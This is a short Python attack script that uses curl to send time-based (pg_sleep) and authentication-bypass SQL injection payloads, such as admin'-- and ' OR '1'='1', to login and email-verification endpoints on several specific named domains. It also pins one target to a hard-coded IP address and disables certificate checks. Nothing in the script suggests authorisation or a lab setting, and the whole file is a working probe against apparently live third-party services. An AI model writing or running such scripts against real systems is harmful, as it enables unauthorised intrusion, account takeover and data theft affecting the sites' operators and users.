import subprocess, json, time
RES = "205.209.110." "82"
def sh(args, t=45):
    p = subprocess.run(args, capture_output=True, text=True, timeout=t)
    return (p.stdout or "") + (p.stderr or "")
def curl_json(url, body, resolve=None):
    args = ["curl","-s","-k","-m","30","-X","POST",url,"-H","Content-Type: application/json","-H","User-Agent: Mozilla/5.0","--data-binary",json.dumps(body),"-w","\nCODE:%{http_code} TIME:%{time_total}"]
    if resolve: args = ["curl","-s","-k","-m","30","--resolve",f"{resolve[0]}:443:{resolve[1]}","-X","POST",url,"-H","Content-Type: application/json","-H","User-Agent: Mozilla/5.0","--data-binary",json.dumps(body),"-w","\nCODE:%{http_code} TIME:%{time_total}"]
    return sh(args)
def curl_get(url, resolve=None):
    if resolve:
        return sh(["curl","-s","-k","-m","30","--resolve",f"{resolve[0]}:443:{resolve[1]}",url,"-H","User-Agent: Mozilla/5.0","-w","\nCODE:%{http_code} TIME:%{time_total}"])
    return sh(["curl","-s","-m","30",url,"-H","User-Agent: Mozilla/5.0","-w","\nCODE:%{http_code} TIME:%{time_total}"])

print("=== g.hotkey.top login SQLi timing (pg_sleep 4)")
base = curl_json("https://g.hotkey.top/api/login", {"username":"zztest1","password":"zzpass1"}, ("g.hotkey.top", RES))
print("base ->", base[-80:].replace("\n"," "), "|", base[:120].replace("\n"," "), flush=True)
pl = [
 ("u1","' OR 1=(SELECT 1 FROM pg_sleep(4))-- ","zzpass1"),
 ("u2","' OR 1=(SELECT 1 FROM pg_sleep(4))--","zzpass1"),
 ("u3","zztest3","' OR 1=(SELECT 1 FROM pg_sleep(4))-- "),
 ("u4","zztest4'; SELECT pg_sleep(4);--","zzpass1"),
 ("u5","zztest5'||(SELECT '' FROM pg_sleep(4))||'","zzpass1"),
 ("u6","zztest6","'||(SELECT '' FROM pg_sleep(4))||'"),
 ("u7","' OR '1'='1'-- ","zzpass1"),
 ("u8","admin'-- ","zzpass1"),
 ("u9","admin' OR '1'='1'-- ","x"),
 ("u10","admin' AND (SELECT 1 FROM pg_sleep(4))=1-- ","x"),
]
for tag,u,pw in pl:
    r = curl_json("https://g.hotkey.top/api/login", {"username":u,"password":pw}, ("g.hotkey.top", RES))
    print(tag, "->", r[:120].replace("\n"," "), "|", r[-70:].replace("\n"," "), flush=True)
print("=== a.hotkey.top login SQLi")
for tag,u,pw in [("base","zztest1","zzpass1"),("u1","' OR 1=(SELECT 1 FROM pg_sleep(4))-- ","zzpass1"),("u2","admin'-- ","x")]:
    r = curl_json("https://a.hotkey.top/api/login", {"username":u,"password":pw}, ("a.hotkey.top", RES))
    print(tag, "->", r[:120].replace("\n"," "), "|", r[-70:].replace("\n"," "), flush=True)
print("=== api.101aix.com New API login (aliyun waf?)")
for tag,u,pw in [("base","zztest1","zzpass1"),("p1","' OR 1=(SELECT 1 FROM pg_sleep(4))-- ","zzpass1")]:
    r = curl_json("https://api.101aix.com/api/user/login", {"username":u,"password":pw})
    print(tag, "->", r[:200].replace("\n"," "), "|", r[-70:].replace("\n"," "), flush=True)
print("=== api.101aix.com verification")
for tag,e in [("base","a@b.com"),("p","a@b.com' OR 1=(SELECT 1 FROM pg_sleep(4))-- ")]:
    r = curl_get("https://api.101aix.com/api/verification?email="+e.replace(" ","%20")+"&code=123456")
    print(tag, "->", r[:200].replace("\n"," "), "|", r[-70:].replace("\n"," "), flush=True)
